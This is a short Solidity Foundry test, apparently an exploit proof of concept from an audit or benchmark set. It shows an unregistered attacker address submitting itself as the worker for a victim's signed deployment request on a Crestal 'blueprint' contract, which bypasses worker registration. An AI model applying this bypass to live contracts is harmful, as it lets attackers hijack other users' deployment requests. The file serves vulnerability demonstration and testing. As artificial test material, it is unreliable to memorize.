// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_149_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        bytes32 pid = keccak256("L05-project");
        string memory proposal = "base64Proposal";
        string memory serverURL = "https://app.crestal.network";

        (bytes memory sig, address victim) = generateSignature(pid, proposal, serverURL);

        vm.prank(victim);
        bytes32 requestID =
            blueprint.createProjectIDAndDeploymentRequestWithSig(pid, proposal, serverURL, sig);

        address attacker = address(0xB0B);
        vm.startPrank(attacker);
        bool ok = _bypass(
            "unregisteredWorkerSubmitsDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, requestID)
        );
        vm.stopPrank();

        assertTrue(ok, "bypass failed");

        (, address assignedWorker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(assignedWorker, attacker, "attacker not assigned as worker");
    }
}
